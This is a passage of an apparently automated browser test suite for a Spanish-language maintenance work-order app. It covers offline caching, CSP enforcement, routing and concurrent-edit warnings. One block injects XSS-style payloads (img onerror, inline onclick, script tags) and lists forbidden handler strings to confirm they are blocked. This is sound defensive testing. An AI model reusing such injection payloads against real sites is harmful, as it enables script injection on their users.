    check('Auditoría (mapa y relojes): sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Auditoría (R-02/M-01): el estilo y el código van en archivos aparte
    // (css/ y js/), cada uno con su huella. El service worker los guarda y
    // los usa sin preguntar a la red; la app abre sin señal; y una versión
    // nueva copia del caché anterior los que no cambiaron (solo baja lo que
    // cambió).
    const htmlTexto = fs.readFileSync(path.join(__dirname, '..', 'index.html'), 'utf8');
    const enLinea = [...htmlTexto.matchAll(/<script>([\s\S]*?)<\/script>/g)].map(m => m[1].length);
    const sellados = [...htmlTexto.matchAll(/(?:src|href)="((?:js|css)\/[\w.-]+\.(?:js|css))\?v=([0-9a-f]{10})"/g)];
    const huellasOk = sellados.every(([, a, h]) => require('crypto').createHash('sha256').update(fs.readFileSync(path.join(__dirname, '..', a))).digest('hex').startsWith(h));
    check('Auditoría R-02: index.html es solo la página (menos de 400 KB) y pide css/ y js/ con su huella',
      Buffer.byteLength(htmlTexto) < 400 * 1024 && Math.max(...enLinea) < 2000 && sellados.length > 30 && huellasOk,
      { kb: Math.round(Buffer.byteLength(htmlTexto) / 1024), scriptMayor: Math.max(...enLinea), sellados: sellados.length, huellasOk });

    SERVIDOR.indiceEnCarpeta = true;
    const ctx = await b.newContext();
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    const p = await ctx.newPage();
    const errs = [];
    p.on('pageerror', e => errs.push(String(e)));
    try {
      await p.goto(BASE, { waitUntil: 'load' });
      const alMando = await p.evaluate(() => new Promise(listo => {
        if (navigator.serviceWorker.controller) return listo(true);
        navigator.serviceWorker.addEventListener('controllerchange', () => listo(true), { once: true });
        setTimeout(() => listo(false), 20000);
      }));
      check('Auditoría R-02: el service worker se instala (con css/ y js/ en su lista) y toma el mando', alMando);
      const deLaApp = u => /\/(js|css)\/[\w.-]+\.(js|css)\?v=/.test(u);
      // Con el service worker al mando, abrir la app no le pide a la red
      // ninguno de los archivos con huella.
      SERVIDOR.pedidos = []; SERVIDOR.anotar = true;
      await p.reload({ waitUntil: 'load' }); await p.waitForTimeout(300);
      const pedidosAbrir = SERVIDOR.pedidos.filter(deLaApp);
      const cargo = await p.evaluate(() => typeof showPanel === 'function' && typeof proyEditarAvance === 'function' && typeof renderEquiposAgregados === 'function');
      check('Auditoría R-02: con el service worker, abrir la app no vuelve a pedir css/ ni js/ (los usa guardados)',
        cargo && pedidosAbrir.length === 0, { cargo, pedidosAbrir: pedidosAbrir.slice(0, 3) });

      // Sin servidor (sin señal): la app abre entera desde el caché.
      SERVIDOR.caido = true;
      await p.reload({ waitUntil: 'load' }); await p.waitForTimeout(500);
      const sinRed = await p.evaluate(() => ({ app: typeof proyEditarAvance === 'function' && typeof showPanel === 'function', estilo: getComputedStyle(document.getElementById('pantallaCarga')).position, entrada: !!document.getElementById('loginPin') }));
      SERVIDOR.caido = false;
      check('Auditoría R-02: sin señal la app abre entera desde el caché (página, estilo y los 34 archivos de código)',
        sinRed.app && sinRed.estilo === 'fixed' && sinRed.entrada, sinRed);

      // Versión nueva del service worker: los archivos con huella se copian
      // del caché anterior, no se vuelven a bajar.
      SERVIDOR.cambios['sw.js'] = t => t.replace(/const CACHE_VERSION = '([^']+)'/, "const CACHE_VERSION = '$1-prueba'");
      SERVIDOR.pedidos = [];
      const nueva = await p.evaluate(async () => {
        const reg = await navigator.serviceWorker.getRegistration();
        await reg.update();
        for (let i = 0; i < 100; i++) {
          const nombres = await caches.keys();
          if (nombres.some(n => n.endsWith('-prueba')) && nombres.length === 1) break;
          await new Promise(x => setTimeout(x, 100));
        }
        const nombres = await caches.keys();
        const cache = await caches.open(nombres[0]);
        const guardados = (await cache.keys()).map(r => r.url).filter(u => /\/(js|css)\/.*\?v=/.test(u));
        return { nombres, guardados: guardados.length };
      });
      const pedidosNueva = SERVIDOR.pedidos.filter(deLaApp);
      check('Auditoría R-02: una versión nueva copia del caché anterior los archivos que no cambiaron (no los vuelve a bajar)',
        nueva.nombres.length === 1 && nueva.nombres[0].endsWith('-prueba') && nueva.guardados === sellados.length && pedidosNueva.length === 0
        && SERVIDOR.pedidos.some(u => /sw\.js/.test(u)),
        { nueva, pedidosNueva: pedidosNueva.slice(0, 3), pedidos: SERVIDOR.pedidos.length });
      check('Auditoría R-02: sin errores de JS', !errs.length, errs.slice(0, 2));
    } finally {
      SERVIDOR.anotar = false; SERVIDOR.caido = false; SERVIDOR.cambios = {}; SERVIDOR.pedidos = []; SERVIDOR.indiceEnCarpeta = false;
      await ctx.close();
    }
  }
  {
    // Auditoría S-03: la CSP ya no permite código en línea. Los botones usan
    // data-on…="…", que lee js/manejadores.js con su propio lector: solo
    // llamadas a funciones de la app con valores fijos, nunca las del
    // navegador. Un dato pintado sin escapar ya no ejecuta nada.
    const htmlTexto = fs.readFileSync(path.join(__dirname, '..', 'index.html'), 'utf8');
    const scriptSrc = (htmlTexto.match(/http-equiv="Content-Security-Policy" content="[^"]*?script-src ([^;"]*)/) || [])[1] || '';
    check('Auditoría S-03: la CSP no permite código en línea (script-src sin unsafe-inline, solo el sitio y 5 huellas)',
      !/unsafe-inline|unsafe-eval/.test(scriptSrc) && /^'self'( 'sha256-[A-Za-z0-9+/=]{44}'){5}$/.test(scriptSrc), scriptSrc);

    const { ctx, p, errs } = await nuevaPagina(b);
    const csp = [];
    p.on('console', m => { if (/Content Security Policy/.test(m.text())) csp.push(m.text().slice(0, 90)); });
    await p.waitForTimeout(300);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const out = {};
      // Ningún elemento de la app lleva on…= en el HTML.
      out.enLinea = [...document.querySelectorAll('*')].flatMap(el => [...el.attributes].filter(a => /^on/i.test(a.name)).map(a => el.tagName + ' ' + a.name));
      out.conDataOn = document.querySelectorAll('[data-onclick]').length;
      // Un dato con código, pintado sin escapar: no corre.
      window.__x = 0;
      const caja = document.createElement('div');
      caja.innerHTML = '<img src="nada.png" onerror="window.__x=1"><button id="pr_en_linea" onclick="window.__x=2">a</button>';
      document.body.appendChild(caja);
      const s = document.createElement('script'); s.textContent = 'window.__x = 3'; document.body.appendChild(s);
      await espera(300);
      document.getElementById('pr_en_linea').click();
      out.inyectado = window.__x;
      // El lector: las del navegador (también las que la app reemplaza:
      // fetch, alert), leer variables, asignar o recorrer objetos, no.
      const rechazo = t => { try { correrManejador(t, document.body, new Event('click')); return 'corrió'; } catch (e) { return /no válido|del navegador|no es una función/.test(e.message) ? 'rechazado' : e.message; } };
      out.rechazos = ["fetch('/x')", "alert('x')", "eval('1')", "open('x')", 'setTimeout("1")', 'document.body.remove()', 'x = 1', "this.style.color = 'red'",
        'window.location()', '_valorDe(this.innerHTML)', '_valorDe(event.view)', 'a[0]()', '(() => 1)()', '_valorDe(`x`)', '_valorDe(1 + 2)', 'noExiste()'].map(t => t + ' → ' + rechazo(t));
      // Lo que sí: funciones de la app con valores fijos y this/event.
      window.__llamadas = [];
      window.__anotar = (...a) => { window.__llamadas.push(a.map(v => (v instanceof Element ? v.id : v))); };
      window.__no = () => false;
      const zona = document.createElement('div');
      zona.innerHTML = `
        <div id="pr_fondo" data-onclick="if (event.target === this) __anotar('fondo')"><span id="pr_hijo">x</span></div>
        <div id="pr_padre" data-onclick="__anotar('padre')"><button id="pr_parar" data-onclick="event.stopPropagation(); __anotar('hijo', this, this.id)">b</button></div>
        <input id="pr_campo" data-oninput="__anotar('input', this.value)" data-onkeydown="if (event.key === 'Enter') { event.preventDefault(); __anotar('enter', -2.5, true, null) }" data-onblur="__anotar('blur', this.dataset.clave)" data-clave="k1">
        <a id="pr_enlace" href="#" data-onclick="return _enlaceConDestino(this)">e</a>
        <a id="pr_enlace2" href="#pr" data-onclick="return __no()">e2</a>
        <div id="pr_hover" data-onmouseover="_fondo(this, 'rgb(1, 2, 3)')" data-onmouseout="_fondo(this, '')" style="width:50px;height:20px">h</div>
        <details id="pr_det" data-ontoggle="__anotar('toggle', this.id)"><summary>s</summary>d</details>
        <button id="pr_cambia" data-onclick="__anotar('antes')">c</button>
        <button id="pr_texto" data-onclick="__anotar(&quot;O'Brien \\&quot;x\\&quot;&quot;, 'a\\u00f1o', 'l\\x41')">t</button>`;
      document.body.appendChild(zona);
      const hash = location.hash;
      document.getElementById('pr_hijo').click();
      document.getElementById('pr_fondo').click();
      document.getElementById('pr_parar').click();
      const campo = document.getElementById('pr_campo');
      campo.focus(); campo.value = 'abc'; campo.dispatchEvent(new Event('input', { bubbles: true }));
      const enter = new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true });
      campo.dispatchEvent(enter);
      campo.dispatchEvent(new KeyboardEvent('keydown', { key: 'a', bubbles: true }));
      campo.blur();
      document.getElementById('pr_enlace').click();
      document.getElementById('pr_enlace2').click();
      await espera(50);
      out.hashIgual = location.hash === hash;
      out.enterCancelado = enter.defaultPrevented;
      const hover = document.getElementById('pr_hover');
      hover.dispatchEvent(new MouseEvent('mouseover', { bubbles: true }));
      out.hoverDentro = hover.style.background;
      hover.dispatchEvent(new MouseEvent('mouseout', { bubbles: true }));
      out.hoverFuera = hover.style.background;
      document.getElementById('pr_det').open = true;
      await espera(50);
      const cambia = document.getElementById('pr_cambia');
      cambia.click();
      cambia.setAttribute('data-onclick', "__anotar('después')");
      cambia.click();
      document.getElementById('pr_texto').click();
      out.llamadas = JSON.stringify(window.__llamadas);
      // Un botón de verdad de la app: el tema cambia con su data-onclick.
      const tema = document.documentElement.getAttribute('data-theme');
      document.querySelector('[data-onclick="alternarTema()"]').click();
      out.tema = tema + ' → ' + document.documentElement.getAttribute('data-theme');
      alternarTema();
      zona.remove(); caja.remove();
      return out;
    });
    check('Auditoría S-03: ningún elemento de la app lleva on…= y los botones usan data-onclick', !r.enLinea.length && r.conDataOn > 50, { enLinea: r.enLinea.slice(0, 3), conDataOn: r.conDataOn });
    check('Auditoría S-03: código metido en un dato (onerror, onclick, <script>) no corre: la CSP lo bloquea',
      r.inyectado === 0 && csp.length >= 2, { inyectado: r.inyectado, csp: csp.slice(0, 3) });
    check('Auditoría S-03: el lector de data-on… rechaza funciones del navegador (aunque la app las reemplace), variables, asignaciones y expresiones',
      r.rechazos.every(x => / → rechazado$/.test(x)), r.rechazos.filter(x => !/ → rechazado$/.test(x)));
    check('Auditoría S-03: data-on… se comporta como el onclick de antes (fondo, stopPropagation, this.value, Enter, blur, return false, hover, toggle, cambio de texto)',
      r.llamadas === JSON.stringify([['fondo'], ['hijo', 'pr_parar', 'pr_parar'], ['input', 'abc'], ['enter', -2.5, true, null], ['blur', 'k1'], ['toggle', 'pr_det'], ['antes'], ['después'], ['O\'Brien "x"', 'año', 'lA']])
      && r.hashIgual && r.enterCancelado && r.hoverDentro === 'rgb(1, 2, 3)' && r.hoverFuera === '' && r.tema === 'light → dark', r);
    // El documento para imprimir (en computador se abre en otra pestaña con
    // la misma CSP): su <script> de imprimir corre porque su huella está en
    // la CSP.
    const [hoja] = await Promise.all([
      ctx.waitForEvent('page'),
      p.evaluate(() => {
        const ventana = window.open('', '_blank');
        _entregarDocumentoImprimible('<!DOCTYPE html><html><head><title>Prueba</title></head><body><p>Hola</p><script>window.onload=()=>window.print()<\/script></body></html>', ventana);
      }),
    ]);
    await hoja.waitForURL(/^blob:/, { timeout: 10000 }).catch(() => {});
    await hoja.waitForLoadState('load').catch(() => {});
    await hoja.waitForTimeout(300);
    const imprimir = await hoja.evaluate(() => ({ url: location.protocol, onload: typeof window.onload, texto: document.querySelector('p').textContent })).catch(e => ({ error: e.message }));
    check('Auditoría S-03: el documento para imprimir sigue lanzando la impresión (su script está permitido por huella)',
      imprimir.url === 'blob:' && imprimir.onload === 'function' && imprimir.texto === 'Hola', imprimir);
    await hoja.close().catch(() => {});
    const esperados = errs.filter(e => !/del navegador|no válido|no es una función|^CSP: /.test(e));
    check('Auditoría S-03: sin errores de JS (fuera de los rechazos a propósito)', !esperados.length, esperados.slice(0, 2));
    await ctx.close();
  }
  {
    // Auditoría R-02 (segunda parte): Chart.js no se baja al abrir la app;
    // se pide la primera vez que una pantalla dibuja una gráfica, llega con
    // los colores del tema y el nombre accesible, y si no se puede bajar la
    // vista queda con su aviso, sin volver a pedirla en bucle (se reintenta
    // al volver la señal).
    // Se cuentan los pedidos de la página; el service worker también lo pide
    // al instalarse (para tenerlo sin señal), y eso no es "abrir la app".
    let bloquear = false;
    const pedidos = [];
    const { ctx, p, errs } = await nuevaPagina(b, { '**/vendor/chart-4.4.0.umd.js*': r => { if (!r.request().serviceWorker()) pedidos.push(bloquear ? 'bloqueado' : 'servido'); return bloquear ? r.abort() : r.continue(); } });
    await p.waitForTimeout(500);
    const alAbrir = await p.evaluate(() => ({ chart: typeof Chart, etiqueta: [...document.scripts].some(s => /chart-4\.4\.0/.test(s.src)) }));
    const pedidosAlAbrir = pedidos.length;
    const r = await p.evaluate(async () => {
      const out = {};
      let llamadas = 0;
      out.listaAntes = _graficasListas(() => { llamadas++; });
      for (let i = 0; i < 50 && typeof Chart === 'undefined'; i++) await new Promise(x => setTimeout(x, 100));
      await new Promise(x => setTimeout(x, 50));
      out.redibujos = llamadas;
      out.chart = typeof Chart;
      out.listaDespues = _graficasListas(() => { llamadas++; });
      out.colores = Chart.defaults.color !== '#666' && !!Chart.registry.plugins.get('graficaAccesible');
      out.otraVez = await _cargarGraficas();
      return out;
    });
    check('Auditoría R-02: al abrir la app no se baja Chart.js; la primera gráfica lo pide, llega con los colores del tema y la vista se vuelve a dibujar',
      alAbrir.chart === 'undefined' && !alAbrir.etiqueta && pedidosAlAbrir === 0 && r.listaAntes === false && r.redibujos === 1 && r.chart === 'function'
      && r.listaDespues === true && r.colores && r.otraVez === true && pedidos.length === 1, { alAbrir, pedidosAlAbrir, r, pedidos });
    await ctx.close();

    // Sin poder bajarla: aviso, sin bucle, y otra vez al volver la señal.
    bloquear = true; pedidos.length = 0;
    const s = await nuevaPagina(b, { '**/vendor/chart-4.4.0.umd.js*': r => { if (!r.request().serviceWorker()) pedidos.push(bloquear ? 'bloqueado' : 'servido'); return bloquear ? r.abort() : r.continue(); } });
    const sinLibreria = await s.p.evaluate(async () => {
      let llamadas = 0;
      const redibujar = () => { llamadas++; _graficasListas(redibujar); };
      _graficasListas(redibujar);
      const cargo = await _cargarGraficas();
      await new Promise(x => setTimeout(x, 300));
      return { cargo, llamadas, chart: typeof Chart };
    });
    const pedidosFallo = pedidos.length;
    bloquear = false;
    const alVolver = await s.p.evaluate(async () => {
      window.dispatchEvent(new Event('online'));
      return { cargo: await _cargarGraficas(), chart: typeof Chart };
    });
    check('Auditoría R-02: si Chart.js no se puede bajar, la vista se redibuja una vez (con su aviso) sin pedirla en bucle, y se reintenta al volver la señal',
      sinLibreria.cargo === false && sinLibreria.llamadas === 1 && sinLibreria.chart === 'undefined' && pedidosFallo === 1
      && alVolver.cargo === true && alVolver.chart === 'function', { sinLibreria, pedidosFallo, alVolver, pedidos });
    check('Auditoría R-02 (gráficas): sin errores de JS', !errs.length && !s.errs.length, [...errs, ...s.errs].slice(0, 2));
    await s.ctx.close();
  }
  {
    // Auditoría (N-01 y N-02): cada pantalla tiene su dirección (#/…); el
    // botón "atrás" vuelve a la anterior, cierra primero una ventana abierta
    // o el menú del celular, y un enlace directo lleva a la pantalla (también
    // a una orden) después de entrar.
    const fake = sheetsEnMemoria();
    const movil = await b.newContext({ viewport: { width: 390, height: 844 }, isMobile: true, hasTouch: true });
    await movil.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await movil.route('**/sheets/v4/**', fake.route);
    const p = await movil.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(500);
    const estado = () => p.evaluate(() => ({ hash: location.hash, panel: document.querySelector('.panel.active')?.id, largo: history.length }));
    const atras = async () => { await p.evaluate(() => history.back()); await p.waitForTimeout(400); return estado(); };
    const inicio = await estado();
    await p.evaluate(async () => {
      document.getElementById('loginOverlay')?.remove();
      window.alert = () => {};
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true; _aplicarRolUI();
      currentUser = { name: 'Ana Prueba', email: 'a@x' };
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      allOrdenes = [{ id: 'OT-0007', NumeroOrden: 'OT-0007', Estado: 'Pendiente', Title: 'Cambio de filtro', tareas: '[]' }];
      showPanel('pendientes');
    });
    const enPendientes = await estado();
    await p.evaluate(() => { showPanel('cronograma'); cronMostrarSubTab('compresores'); });
    await p.waitForTimeout(300);
    const enReporte = await estado();
    await p.evaluate(() => cronMostrarSubTab('secadores'));
    const otraPestana = await estado();
    // Una ventana abierta: "atrás" la cierra (como Cancelar) y no cambia de pantalla.
    const respuesta = p.evaluate(() => confirmarAccion({ titulo: '¿Borrar el reporte?', aceptar: 'Eliminar' }));
    await p.waitForTimeout(300);
    const conVentana = await atras();
    const cancelo = await respuesta;
    const ventanas = await p.evaluate(() => document.querySelectorAll('.confirmar-fondo').length);
    // El menú del celular abierto: "atrás" lo cierra.
    await p.evaluate(() => toggleSidebarMovil(true));
    const conMenu = await atras();
    const menuAbierto = await p.evaluate(() => document.getElementById('sidebarOperaciones').classList.contains('abierto'));
    // Ahora sí vuelve a la pantalla anterior, y luego a Inicio.
    const vuelvePortada = await atras();
    vuelvePortada.portada = await p.evaluate(() => _enPortada('cronograma'));
    const vuelve = await atras();
    const vuelveInicio = await atras();
    // Adelante y el detalle de una orden.
    await p.evaluate(() => { showPanel('lista'); verDetalle('OT-0007'); });
    await p.waitForTimeout(300);
    const enOrden = await estado();
    const compartido = await p.evaluate(async () => {
      Object.defineProperty(navigator, 'share', { configurable: true, value: undefined });
      let copiado = ''; Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText: async t => { copiado = t; } } });
      await compartirEnlaceOrden();
      return { copiado, aviso: document.querySelector('#avisos .aviso-texto')?.textContent || '' };
    });
    const deOrden = await atras();
    check('Rutas: cada pantalla tiene su dirección; el reporte suma un paso sobre la portada y cambiar de reporte no suma más',
      inicio.hash === '#/inicio' && enPendientes.hash === '#/pendientes' && enReporte.hash === '#/cronograma/compresores'
      && otraPestana.hash === '#/cronograma/secadores' && otraPestana.largo === enReporte.largo && enReporte.largo === enPendientes.largo + 2,
      { inicio, enPendientes, enReporte, otraPestana });
    check('Rutas: "atrás" con una ventana abierta la cierra como Cancelar y se queda en la pantalla',
      cancelo === false && ventanas === 0 && conVentana.hash === '#/cronograma/secadores' && conVentana.panel === 'panel-cronograma', { cancelo, ventanas, conVentana });
    check('Rutas: "atrás" con el menú del celular abierto lo cierra y se queda en la pantalla',
      !menuAbierto && conMenu.panel === 'panel-cronograma' && conMenu.hash === '#/cronograma/secadores', { menuAbierto, conMenu });
    check('Rutas: "atrás" vuelve a la portada de Reportes, luego a la pantalla anterior (Pendientes) y a Inicio, en vez de salir de la app',
      vuelvePortada.hash === '#/cronograma' && vuelvePortada.portada && vuelve.panel === 'panel-pendientes' && vuelve.hash === '#/pendientes' && vuelveInicio.panel === 'panel-inicio' && vuelveInicio.hash === '#/inicio', { vuelvePortada, vuelve, vuelveInicio });
    check('Rutas: una orden tiene su dirección (#/orden/OT-0007) y "atrás" vuelve a la lista',
      enOrden.hash === '#/orden/OT-0007' && enOrden.panel === 'panel-detalle' && deOrden.panel === 'panel-lista' && deOrden.hash === '#/lista', { enOrden, deOrden });
    check('Rutas: "Compartir" en la orden copia su enlace directo y lo dice',
      /\/index\.html#\/orden\/OT-0007$/.test(compartido.copiado) && /Enlace de la orden OT-0007 copiado/.test(compartido.aviso), compartido);
    check('Rutas: sin errores de JS', !errs.length, errs.slice(0, 2));
    await movil.close();

    // Enlace directo: sin sesión queda pendiente; con la sesión y la sede, lleva ahí.
    const ctx2 = await b.newContext();
    await ctx2.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    const p2 = await ctx2.newPage();
    await p2.goto(BASE + '#/cronograma/compresores', { waitUntil: 'load' }); await p2.waitForTimeout(500);
    const sinSesion = await p2.evaluate(() => ({ login: !!document.getElementById('loginOverlay'), pendiente: sessionStorage.getItem('rutaPendiente'), hash: location.hash }));
    await ctx2.close();
    const cols = await (async () => { const c = await b.newContext(); const q = await c.newPage(); await q.goto(BASE, { waitUntil: 'load' }); const x = await q.evaluate(() => ({ cols: SHEETS_COLS, id: OPERACIONES.zipaquira.spreadsheetId })); await c.close(); return x; })();
    const fila = cols.cols.map(c => ({ NumeroOrden: 'OT-0007', Title: 'Cambio de filtro', Estado: 'Pendiente', Equipo: 'JOY 2', FechaCreacion: '2026-11-18' }[c] || ''));
    fake.crear(cols.id, 'Ordenes', [cols.cols, fila]);
    const ctx3 = await b.newContext();
    await ctx3.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await ctx3.route('**/sheets/v4/**', fake.route);
    await ctx3.addInitScript(() => {
      sessionStorage.setItem('gUser', JSON.stringify({ name: 'Prueba', email: 'p@x', initials: 'PR' }));
      sessionStorage.setItem('gToken', 'SESS.x'); sessionStorage.setItem('gRol', 'admin');
      sessionStorage.setItem('operacionAutenticada', 'zipaquira');
      try { localStorage.setItem('operacionActual', 'zipaquira'); } catch (e) {}
    });
    const p3 = await ctx3.newPage();
    const errs3 = []; p3.on('pageerror', e => errs3.push(String(e)));
    await p3.goto(BASE + '#/orden/OT-0007', { waitUntil: 'load' }); await p3.waitForTimeout(2000);
    const directo = await p3.evaluate(() => ({ hash: location.hash, panel: document.querySelector('.panel.active')?.id, numero: document.querySelector('#panel-detalle .order-num')?.textContent, pendiente: sessionStorage.getItem('rutaPendiente') }));
    await p3.evaluate(() => history.back()); await p3.waitForTimeout(400);
    const trasDirecto = await p3.evaluate(() => ({ hash: location.hash, panel: document.querySelector('.panel.active')?.id }));
    {
      // Auditoría (D-03): dos personas editan la misma orden. La segunda en
      // guardar ya no borra sin aviso lo de la primera: se le pregunta.
      const fakeE = sheetsEnMemoria();
      const ctxE = await b.newContext();
      await ctxE.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      await ctxE.route('**/sheets/v4/**', fakeE.route);
      const pE = await ctxE.newPage();
      const errsE = []; pE.on('pageerror', e => errsE.push(String(e)));
      await pE.goto(BASE, { waitUntil: 'load' }); await pE.waitForTimeout(400);
      const { colsE, idE } = await pE.evaluate(() => ({ colsE: SHEETS_COLS, idE: OPERACIONES.zipaquira.spreadsheetId }));
      const filaE = v => colsE.map(c => ({ NumeroOrden: 'OT-77', Title: v.titulo, Equipo: 'CB1', Estado: 'Pendiente', FechaCreacion: '2026-11-18', ActualizadoEn: v.en, ActualizadoPor: v.por }[c] || ''));
      fakeE.crear(idE, 'Ordenes', [colsE, filaE({ titulo: 'Cambio de aceite', en: '2026-11-19T13:00:00.000Z', por: 'Ana Prueba' })]);
      const ordenHoja = () => { const h = fakeE.hoja(idE, 'Ordenes'); const f = h.find(x => x[0] === 'OT-77') || []; return { titulo: f[h[0].indexOf('Title')], en: f[h[0].indexOf('ActualizadoEn')], por: f[h[0].indexOf('ActualizadoPor')], estado: f[h[0].indexOf('Estado')] }; };
      const otraPersona = (titulo, en) => { const h = fakeE.hoja(idE, 'Ordenes'); const f = h.find(x => x[0] === 'OT-77'); f[h[0].indexOf('Title')] = titulo; f[h[0].indexOf('ActualizadoEn')] = en; f[h[0].indexOf('ActualizadoPor')] = 'Pedro Gómez'; };
      await pE.evaluate(async () => {
        document.getElementById('loginOverlay')?.remove();
        window.alert = () => {}; window.__preguntas = []; window.__respuesta = false;
        window.confirmarAccion = async o => { window.__preguntas.push(o.titulo + ' | ' + o.texto + ' | ' + o.aceptar + ' / ' + o.cancelar); return window.__respuesta; };
        googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true; _aplicarRolUI();
        currentUser = { name: 'Ana Prueba', email: 'a@x' };
        operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
        allOrdenes = [{ id: 'OT-77', NumeroOrden: 'OT-77', Title: 'Cambio de aceite', Equipo: 'CB1', Estado: 'Pendiente', ActualizadoEn: '2026-11-19T13:00:00.000Z', tareas: [], repuestos: [], insumos: [], servicios: [] }];
        showPanel('pendientes'); abrirModalCompletar('OT-77');
        document.getElementById('e_descripcion').value = 'Cambio de aceite y filtro (Ana)';
      });
      otraPersona('Cambio de aceite (Pedro)', '2026-11-19T13:20:00.000Z');
      const r1 = await pE.evaluate(async () => { await guardarEdicion(); await new Promise(x => setTimeout(x, 300));
        return { preguntas: window.__preguntas.slice(), editor: document.getElementById('e_descripcion').value, aviso: [...document.querySelectorAll('#avisos .aviso-texto')].map(a => a.textContent).join(' | ') }; });
      const tras1 = ordenHoja();
      // Ahora con los cambios de Pedro a la vista, Ana edita y guarda: sin pregunta.
      const r2 = await pE.evaluate(async () => { window.__preguntas = [];
        document.getElementById('e_descripcion').value = 'Cambio de aceite (Pedro) + filtro (Ana)'; await guardarEdicion();
        return { preguntas: window.__preguntas.length }; });
      const tras2 = ordenHoja();
      // Pedro guarda otra vez; esta vez Ana elige guardar encima.
      otraPersona('Pedro de nuevo', '2026-11-19T14:00:00.000Z');
      const r3 = await pE.evaluate(async () => { window.__preguntas = []; window.__respuesta = true;
        document.getElementById('e_descripcion').value = 'Versión final de Ana'; await guardarEdicion();
        return { preguntas: window.__preguntas.length }; });
      const tras3 = ordenHoja();
      // Un guardado propio con el editor abierto (el estado que cambia solo) no es "otra persona".
      const r4 = await pE.evaluate(async () => { window.__preguntas = []; window.__respuesta = false;
        await actualizarOrdenEnSheets('OT-77', { Estado: 'En ejecución' });
        document.getElementById('e_descripcion').value = 'Versión final de Ana, revisada'; await guardarEdicion();
        return { preguntas: window.__preguntas.length }; });
      const tras4 = ordenHoja();
      check('Edición simultánea: si otra persona guardó la orden mientras se editaba, pregunta quién y cuándo en vez de borrar sus cambios',
        r1.preguntas.length === 1 && /^Otra persona cambió esta orden \| Pedro Gómez guardó cambios en la orden OT-77 a las .+ mientras la editabas\./.test(r1.preguntas[0])
        && /Guardar mis cambios encima \/ Ver sus cambios$/.test(r1.preguntas[0])
        && tras1.titulo === 'Cambio de aceite (Pedro)' && tras1.en === '2026-11-19T13:20:00.000Z', { r1, tras1 });
      check('Edición simultánea: "Ver sus cambios" abre la orden como la dejó la otra persona y lo dice',
        r1.editor === 'Cambio de aceite (Pedro)' && /se abrió con los cambios de Pedro Gómez/.test(r1.aviso), r1);
      check('Edición simultánea: guardar sobre la versión al día no pregunta y deja quién y cuándo guardó',
        r2.preguntas === 0 && tras2.titulo === 'Cambio de aceite (Pedro) + filtro (Ana)' && tras2.por === 'Ana Prueba' && /^2026-|^20\d\d-/.test(tras2.en) && tras2.en !== tras1.en, { r2, tras2 });
      check('Edición simultánea: "Guardar mis cambios encima" escribe lo del editor',
        r3.preguntas === 1 && tras3.titulo === 'Versión final de Ana' && tras3.por === 'Ana Prueba', { r3, tras3 });
      check('Edición simultánea: un guardado propio con el editor abierto (el estado que cambia solo) no cuenta como otra persona',
        r4.preguntas === 0 && tras4.titulo === 'Versión final de Ana, revisada' && tras4.estado === 'En ejecución', { r4, tras4 });
      check('Edición simultánea: sin errores de JS', !errsE.length, errsE.slice(0, 2));
      await ctxE.close();
    }
    check('Enlace directo: sin sesión, la dirección queda pendiente para después de entrar',
      sinSesion.login && sinSesion.pendiente === 'cronograma/compresores' && sinSesion.hash === '#/inicio', sinSesion);
    check('Enlace directo: con sesión, #/orden/OT-0007 abre esa orden y "atrás" lleva a Inicio',
      directo.hash === '#/orden/OT-0007' && directo.panel === 'panel-detalle' && directo.numero === 'OT-0007' && directo.pendiente === null
      && trasDirecto.panel === 'panel-inicio' && trasDirecto.hash === '#/inicio' && !errs3.length, { directo, trasDirecto, errs: errs3.slice(0, 2) });
    {
      // El enlace del correo de nivel de aceite (avisos-aceite-apps-script.gs)
      // abre "Nueva orden" de Perú con el equipo, la descripción, la tarea y
      // la prioridad de llenado de aceite ya puestos.
      const ctx4 = await b.newContext();
      await ctx4.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      await ctx4.route('**/sheets/v4/**', fake.route);
      await ctx4.addInitScript(() => {
        sessionStorage.setItem('gUser', JSON.stringify({ name: 'Prueba', email: 'p@x', initials: 'PR' }));
        sessionStorage.setItem('gToken', 'SESS.x'); sessionStorage.setItem('gRol', 'admin');
        sessionStorage.setItem('operacionAutenticada', 'peru');
        try { localStorage.setItem('operacionActual', 'peru'); } catch (e) {}
      });
      const p4 = await ctx4.newPage();
      const errs4 = []; p4.on('pageerror', e => errs4.push(String(e)));
      await p4.goto(BASE + '#/nueva?sede=peru&equipo=CB3&aceite=Medio%20bajo&lectura=RC-0001&fecha=2026-12-03', { waitUntil: 'load' }); await p4.waitForTimeout(2000);
      await p4.evaluate(() => {
        window.__forma = () => ({ panel: document.querySelector('.panel.active')?.id, hash: location.hash, equipo: document.getElementById('f_equipo').value,
          descripcion: document.getElementById('f_descripcion').value, tipo: document.getElementById('f_tipo').value, prioridad: document.getElementById('f_prioridad').value,
          observaciones: document.getElementById('f_observaciones').value,
          tareas: [...document.querySelectorAll('#tbody_tareas tr input[type="text"]:first-child')].map(i => i.value).filter(Boolean).join(' | '),
          pendiente: sessionStorage.getItem('rutaPendiente') });
      });
      const aceite = await p4.evaluate(() => window.__forma());
